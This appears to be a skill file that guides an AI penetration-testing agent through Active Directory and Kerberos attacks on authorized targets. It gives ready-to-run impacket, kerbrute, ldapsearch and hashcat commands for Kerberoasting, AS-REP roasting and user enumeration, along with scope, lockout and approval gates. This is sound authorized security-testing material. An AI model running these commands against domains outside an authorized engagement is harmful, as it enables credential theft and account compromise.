---
name: ad-kerberos
description: "Invoke this skill for Active Directory / Kerberos work on an authorized, in-scope domain: domain recon over LDAP/SMB, Kerberoasting (GetUserSPNs), AS-REP roasting (GetNPUsers), user/SPN enumeration (kerbrute), and credential-material handling. It gives the exact impacket/kerbrute/ldapsearch invocations, routes them through the task network, and turns the result into facts and evidence-backed findings. A roastable ticket or a crackable hash is a lead, not a finding until the credential is validated and the impact is measured. Nothing here overrides scope, the intercept/guard approval layer, or target safety."
---

# ad-kerberos: Active Directory & Kerberos under program-policy gates

This skill covers the credentialed and low-privilege AD attack surface: enumeration over
**LDAP (389/636)**, **SMB (445)** and **Kerberos (88)**, plus the two offline-crack roasting
techniques that need only a single valid domain account (or, for AS-REP, sometimes none).

Tools baked into the worker image (`/usr/local/bin`):

- `impacket-GetUserSPNs` — Kerberoasting: request TGS tickets for accounts with an SPN.
- `impacket-GetNPUsers` — AS-REP roasting: accounts with `DONT_REQ_PREAUTH`.
- `impacket-secretsdump`, `impacket-psexec`, `impacket-wmiexec` — **loud / high-impact**, gated.
- `kerbrute` — Kerberos user enumeration and password spraying (needs no creds).
- `ldapsearch` (ldap-utils), `smbclient`, `kinit`/`klist` (krb5-user) — recon and TGT handling.

Use `impacket-GetUserSPNs` and `impacket-GetNPUsers` for the **offline** path: they pull
crackable material and never touch the target again while you crack. Keep `secretsdump`,
`psexec`, `wmiexec` for when the engagement explicitly authorizes credentialed code execution.

---

## Hard gates (read before running anything)

1. **Authorization & scope.** The Domain Controller and every host you touch must be inside
   the task's authorized scope. One intent = one named pass against one in-scope DC/host or an
   in-scope list you wrote. Material harvested from an out-of-scope host is intel, never a
   finding and never auto-scoped.
2. **Program policy first.** AD attacks are authenticated and noisy, and roasting touches
   privileged accounts. Read the rules of engagement, then choose:
   - **Credentialed testing not authorized, or AD out of scope** → **do not run anything in
     this skill.** Record the decision as a fact and stop.
   - **Recon + roasting authorized** → use the **offline profile** (below): GetUserSPNs /
     GetNPUsers / LDAP read / kerbrute user-enum only. Crack offline, off the network.
   - **Credentialed execution** (`secretsdump`, `psexec`, `wmiexec`, DCSync, password spraying
     at scale) → **explicit written permission only**, lowest volume, never against production
     during business hours unless the ROE says so. Each of these trips the `intercept`/`guard`
     approval layer; do not try to bypass it.
3. **Clock skew.** Kerberos rejects tickets when the worker clock differs from the DC by more
   than ~5 minutes. If a request fails with `KRB_AP_ERR_SKEW`, sync first:
   `sudo ntpdate <dc>` is usually unavailable in the worker — instead read the DC time from an
   SMB/LDAP response and pass `-k` with a `kinit`-obtained ticket, or note the skew as a
   blocker in a fact and stop. Never silently fake a time.
4. **Spraying is destructive to accounts.** A password spray can lock out every account in the
   domain. Only spray with written permission, honor the domain lockout threshold (read it
   from LDAP first: `lockoutThreshold`), stay at least one attempt below it per window, and
   record the window you used.
5. **Routing.** The worker reaches the target only on the per-task network / egress proxy.
   Address the DC by the in-scope hostname or IP you were given. If the DC is only reachable
   through the SOCKS egress proxy, prefix impacket with `proxychains -q` (config already points
   at the task proxy). Direct, non-proxied connections to anything outside scope are forbidden.

---

## Resolve the domain first (cheap, low-noise)

Before roasting, pin down the realm, the DC and the naming context. These are read-only LDAP
and are safe under the offline profile.

```bash
# Anonymous / low-priv LDAP: base naming context and domain functional level.
ldapsearch -x -H ldap://$DC -s base namingContexts

# With a domain account, read the lockout policy BEFORE any spray.
ldapsearch -x -H ldap://$DC -D "$USER@$DOMAIN" -w "$PASS" \
  -b "$BASE_DN" "(objectClass=domainDNS)" lockoutThreshold lockoutDuration maxPwdAge
```

Record the realm, DC FQDN, base DN and lockout policy with `record_fact`
(`source=target_response`, `confidence=observed`). These are facts, not findings.

## Kerberoasting (the main event)

Needs **one** valid domain account (any privilege). Requests TGS-REP tickets for every account
that has a Service Principal Name; those tickets are encrypted with the service account's
password hash, which you crack offline.

```bash
# Enumerate SPNs and dump roastable hashes straight to a workspace file.
impacket-GetUserSPNs "$DOMAIN/$USER:$PASS" -dc-ip "$DC" \
  -request -outputfile /workspace/kerberoast.hashes

# Then crack OFF the network. hashcat mode 13100 = Kerberos 5 TGS-REP (etype 23, RC4).
#   hashcat -m 13100 /workspace/kerberoast.hashes /opt/wordlists/<list>
# etype 17/18 (AES) tickets are mode 19600/19700 and far slower — note which you got.
```

- Prefer accounts whose tickets are **RC4 (etype 23)** — they crack orders of magnitude faster.
  `GetUserSPNs` reports the etype; record it.
- A dumped hash is **not** a finding. It becomes a finding only once you crack it to a real
  password **and** show the account's privilege (e.g. the SPN belongs to a service account in a
  privileged group). Measure impact: what does that credential actually reach?

## AS-REP roasting (no account needed if any user has pre-auth disabled)

```bash
# With a user list (from kerbrute or LDAP); -no-pass means no creds required.
impacket-GetNPUsers "$DOMAIN/" -dc-ip "$DC" -no-pass -usersfile /workspace/users.txt \
  -format hashcat -outputfile /workspace/asrep.hashes
#   hashcat -m 18200 /workspace/asrep.hashes /opt/wordlists/<list>
```

## User / SPN enumeration with kerbrute (no creds)

```bash
# Valid-user enumeration is quiet (pre-auth probe, no lockout).
kerbrute userenum -d "$DOMAIN" --dc "$DC" /opt/wordlists/<userlist> -o /workspace/users.txt
```

Password spraying (`kerbrute passwordspray`) is **gated** — see hard gate 4.

---

## Turning results into facts and findings

Follow the **finding-evidence** skill. For AD specifically:

- **Facts** (`record_fact`): realm, DC, base DN, lockout policy, the list of SPNs/roastable
  accounts, the etype of each ticket, enumerated valid users. `source=target_response` or
  `tool_output`. These never prove a goal on their own.
- **Finding** (`report_finding`) **only after** you crack a hash to a usable credential and
  establish what it reaches. `vulnclass` e.g. `kerberoasting` / `as-rep-roasting` /
  `weak-service-account-password`. Put the **cracked account name and its privilege** and the
  **crack method** in the evidence; **never paste the plaintext password or the full hash** into
  the finding body — reference the workspace file and quote only enough to prove it
  (`≥12 runes`, `untrusted`). Severity follows the privilege of the reached account.
- Credential material (`/workspace/*.hashes`, cracked creds) stays in the workspace and the
  evidence store. Do not exfiltrate it and do not reuse it outside the authorized scope.

## What does NOT belong here UNLESS OTHERWISE INSTRUCTED

- DCSync / NTDS extraction, Golden/Silver tickets, delegation abuse and lateral movement are
  **post-exploitation** and need their own explicit authorization and (for the loud impacket
  tools) the approval layer. This skill stops at: roast → crack → prove the credential.
- Never fabricate a ticket, a hash, a crack result, or a traffic id. An uncracked hash is a
  lead, nothing more.
